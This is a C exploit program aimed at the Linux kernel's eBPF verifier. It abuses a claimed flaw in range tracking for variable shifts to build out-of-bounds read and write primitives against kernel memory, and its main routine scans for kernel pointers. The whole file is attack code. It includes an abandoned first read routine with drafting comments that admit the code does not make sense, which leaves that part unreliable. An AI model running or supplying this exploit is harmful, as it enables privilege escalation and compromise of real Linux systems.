#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <errno.h>
#include <sys/syscall.h>
#include <linux/bpf.h>

/*
 * BPF instruction helpers - using numeric opcodes for brevity
 */
#define I(c,d,s,o,i) ((struct bpf_insn){c,d,s,o,i})

/* Load map fd into register (BPF_PSEUDO_MAP_FD = 1) */
#define LDF(D,F) I(0x18,D,1,0,F),I(0,0,0,0,0)

/* Basic ALU/MOV */
#define MI(D,V) I(0xb7,D,0,0,V)          /* mov64 imm */
#define MR(D,S) I(0xbf,D,S,0,0)          /* mov64 reg */
#define AI(O,D,V) I(0x07|(O),D,0,0,V)    /* alu64 imm */
#define AR(O,D,S) I(0x0f|(O),D,S,0,0)    /* alu64 reg */
#define AI32(O,D,V) I(0x04|(O),D,0,0,V)  /* alu32 imm */
#define AR32(O,D,S) I(0x0c|(O),D,S,0,0)  /* alu32 reg */

/* Memory */
#define LX(D,S,O) I(0x79,D,S,O,0)        /* ldx dw */
#define LXW(D,S,O) I(0x61,D,S,O,0)       /* ldx w */
#define SX(D,S,O) I(0x7b,D,S,O,0)        /* stx dw */
#define SXW(D,S,O) I(0x63,D,S,O,0)       /* stx w */
#define STI(D,O,V) I(0x7a,D,0,O,V)       /* st imm dw */
#define STIW(D,O,V) I(0x62,D,0,O,V)      /* st imm w */

/* Jump */
#define JI(O,D,V,F) I(0x05|(O),D,0,F,V)  /* jmp imm */
#define JR(O,D,S,F) I(0x0d|(O),D,S,F,0)  /* jmp reg */
#define JA(F) I(0x05,0,0,F,0)            /* ja */

/* Call and exit */
#define CALL(N) I(0x85,0,0,0,N)
#define EX() I(0x95,0,0,0,0)

/* Helpers */
#define BPF_FUNC_map_lookup_elem 1

int mfd;
char log_buf[8192];

int bpf_(int c, union bpf_attr *a, int s) {
    return syscall(__NR_bpf, c, a, s);
}

int map_c() {
    union bpf_attr a = {
        .map_type = 2,  /* BPF_MAP_TYPE_ARRAY */
        .key_size = 4,
        .value_size = 0x100,
        .max_entries = 1
    };
    return bpf_(0, &a, sizeof(a));
}

int map_u(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(2, &a, sizeof(a));
}

int map_l(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(1, &a, sizeof(a));
}

int prog_l(struct bpf_insn *p, int n) {
    union bpf_attr a = {
        .prog_type = 1,  /* BPF_PROG_TYPE_SOCKET_FILTER */
        .insns = (uint64_t)p,
        .insn_cnt = n,
        .license = (uint64_t)"GPL",
        .log_level = 2,
        .log_size = sizeof(log_buf),
        .log_buf = (uint64_t)log_buf
    };
    int r = bpf_(5, &a, sizeof(a));
    if (r < 0) printf("ERR:%d\n%s\n", errno, log_buf);
    return r;
}

int prog_r(int f) {
    char d[64] = {0};
    union bpf_attr a = {
        .test.prog_fd = f,
        .test.data_in = (uint64_t)d,
        .test.data_size_in = 64,
        .test.repeat = 1
    };
    return bpf_(10, &a, sizeof(a));
}

/*
 * OOB read exploit using the verifier bypass.
 *
 * Strategy:
 * 1. Call map_lookup_elem to get pointer to map value
 * 2. Use variable shift to create a scalar the verifier tracks incorrectly
 * 3. Add this to the map pointer to read OOB
 */
int oob_read(int64_t off) {
    struct bpf_insn p[] = {
        /* r10 is frame pointer */
        /* Store key = 0 on stack at fp-4 */
        STIW(10, -4, 0),

        /* r1 = map_fd, r2 = &key (fp-4) */
        LDF(1, mfd),
        MR(2, 10),
        AI(0x00, 2, -4),  /* r2 = fp - 4 */

        /* call map_lookup_elem */
        CALL(BPF_FUNC_map_lookup_elem),

        /* r0 = pointer to map value or NULL */
        /* Check for NULL */
        JI(0x10, 0, 0, 1),  /* if r0 == 0, exit */
        EX(),

        /* r6 = map value pointer (save it) */
        MR(6, 0),

        /* r7 = map[0] (first 8 bytes - user controlled shift amount) */
        LX(7, 6, 0),

        /* r7 = r7 & 0x3F (bound to [0, 63]) */
        AI(0x50, 7, 0x3F),

        /* r8 = 1 */
        MI(8, 1),

        /*
         * r8 = r8 << r7 (variable shift!)
         *
         * This is the bug: verifier computes dst range for variable shifts
         * without src_is_const. Result is [1, 2^63].
         */
        AR(0x60, 8, 7),

        /* r9 = 63 */
        MI(9, 63),

        /*
         * r8 = r8 ARSH r9 (arithmetic right shift by 63)
         *
         * If r8 was positive (< 2^63): result is 0
         * If r8 was negative (= 2^63 when r7=63): result is -1 (0xFFFF...FFFF)
         */
        AR(0xc0, 8, 9),

        /*
         * Now r8 is 0 or 0xFFFFFFFFFFFFFFFF
         * Verifier may have tracked this incorrectly due to the bug.
         */

        /* Build offset in r1 */
        MI(1, off & 0xFFFFFFFF),
        MI(2, (off >> 32) & 0xFFFFFFFF),
        AI(0x60, 2, 32),    /* r2 <<= 32 */
        AR(0x40, 1, 2),     /* r1 |= r2 */

        /* r8 = r8 & offset */
        AR(0x50, 8, 1),

        /* r6 = r6 + r8 (add OOB offset to pointer) */
        AR(0x00, 6, 8),

        /* Read from pointer */
        LX(0, 6, 0),

        /* Store result to map[8] via original pointer */
        /* First get map pointer again */
        STIW(10, -4, 0),
        LDF(1, mfd),
        MR(2, 10),
        AI(0x00, 2, -4),
        CALL(BPF_FUNC_map_lookup_elem),
        JI(0x10, 0, 0, 1),
        EX(),

        /* Store read value at map[8] */
        MR(1, 0),        /* r1 = map pointer */
        MR(2, 6),        /* r2 = computed pointer (may be OOB) - wait this doesn't make sense */

        /* Let me just store r0's previous value... hmm need to rethink */
        /* Actually the r0 from earlier was overwritten. Let me fix. */

        MI(0, 0),
        EX(),
    };

    return prog_l(p, sizeof(p) / sizeof(p[0]));
}

/*
 * Better OOB read - preserve result
 */
int oob_read2(int64_t off) {
    struct bpf_insn p[] = {
        /* Store key = 0 at fp-8 */
        STI(10, -8, 0),

        /* r1 = map_fd, r2 = &key */
        LDF(1, mfd),
        MR(2, 10),
        AI(0x00, 2, -8),
        CALL(BPF_FUNC_map_lookup_elem),
        JI(0x10, 0, 0, 1),
        EX(),

        /* r6 = map value pointer */
        MR(6, 0),

        /* r7 = map[0] & 0x3F */
        LX(7, 6, 0),
        AI(0x50, 7, 0x3F),

        /* r8 = 1 << r7 */
        MI(8, 1),
        AR(0x60, 8, 7),

        /* r8 = r8 ARSH 63 */
        MI(9, 63),
        AR(0xc0, 8, 9),

        /* Build offset, r8 = r8 & offset */
        MI(1, off & 0xFFFFFFFF),
        MI(2, (off >> 32) & 0xFFFFFFFF),
        AI(0x60, 2, 32),
        AR(0x40, 1, 2),
        AR(0x50, 8, 1),

        /* Save r6 in r9 before adding offset */
        MR(9, 6),

        /* r6 = r6 + r8 */
        AR(0x00, 6, 8),

        /* r7 = *r6 (OOB read) */
        LX(7, 6, 0),

        /* Store result back to map[8] using saved pointer r9 */
        SX(9, 7, 8),

        /* Also store the offset that was used at map[16] */
        SX(9, 8, 16),

        MI(0, 0),
        EX(),
    };

    return prog_l(p, sizeof(p) / sizeof(p[0]));
}

/*
 * OOB write
 */
int oob_write(int64_t off, uint64_t val) {
    struct bpf_insn p[] = {
        STI(10, -8, 0),
        LDF(1, mfd),
        MR(2, 10),
        AI(0x00, 2, -8),
        CALL(BPF_FUNC_map_lookup_elem),
        JI(0x10, 0, 0, 1),
        EX(),

        MR(6, 0),
        LX(7, 6, 0),
        AI(0x50, 7, 0x3F),

        MI(8, 1),
        AR(0x60, 8, 7),
        MI(9, 63),
        AR(0xc0, 8, 9),

        MI(1, off & 0xFFFFFFFF),
        MI(2, (off >> 32) & 0xFFFFFFFF),
        AI(0x60, 2, 32),
        AR(0x40, 1, 2),
        AR(0x50, 8, 1),
        AR(0x00, 6, 8),

        /* Build value to write */
        MI(3, val & 0xFFFFFFFF),
        MI(4, (val >> 32) & 0xFFFFFFFF),
        AI(0x60, 4, 32),
        AR(0x40, 3, 4),

        /* Write */
        SX(6, 3, 0),

        MI(0, 0),
        EX(),
    };

    return prog_l(p, sizeof(p) / sizeof(p[0]));
}

uint64_t arb_read(int64_t off) {
    uint32_t k = 0;
    uint64_t v[32] = {0};
    v[0] = 63;  /* Trigger ARSH to -1 */
    map_u(&k, v);

    int fd = oob_read2(off);
    if (fd < 0) return 0;

    prog_r(fd);
    close(fd);

    map_l(&k, v);
    return v[1];  /* Result stored at offset 8 */
}

void arb_write(int64_t off, uint64_t val) {
    uint32_t k = 0;
    uint64_t v[32] = {0};
    v[0] = 63;
    map_u(&k, v);

    int fd = oob_write(off, val);
    if (fd < 0) return;

    prog_r(fd);
    close(fd);
}

int main() {
    printf("=== eBPF OOB Exploit ===\n");

    mfd = map_c();
    if (mfd < 0) {
        perror("map_create");
        return 1;
    }
    printf("[+] Map fd: %d\n", mfd);

    printf("[*] Testing OOB read at offset 0...\n");
    uint64_t v = arb_read(0);
    printf("    Result: 0x%lx\n", v);

    printf("[*] Testing OOB read at offset 0x100...\n");
    v = arb_read(0x100);
    printf("    Result: 0x%lx\n", v);

    printf("[*] Testing OOB read at offset 0x1000...\n");
    v = arb_read(0x1000);
    printf("    Result: 0x%lx\n", v);

    /* Scan for kernel pointers */
    printf("[*] Scanning for kernel pointers...\n");
    for (int64_t o = 0; o < 0x4000; o += 8) {
        v = arb_read(o);
        if ((v & 0xFFFF000000000000ULL) == 0xFFFF000000000000ULL) {
            printf("    [+] Found kernel ptr at +0x%lx: 0x%lx\n", o, v);
            if (o > 0x200) break;  /* Found some pointers, enough for now */
        }
    }

    close(mfd);
    return 0;
}
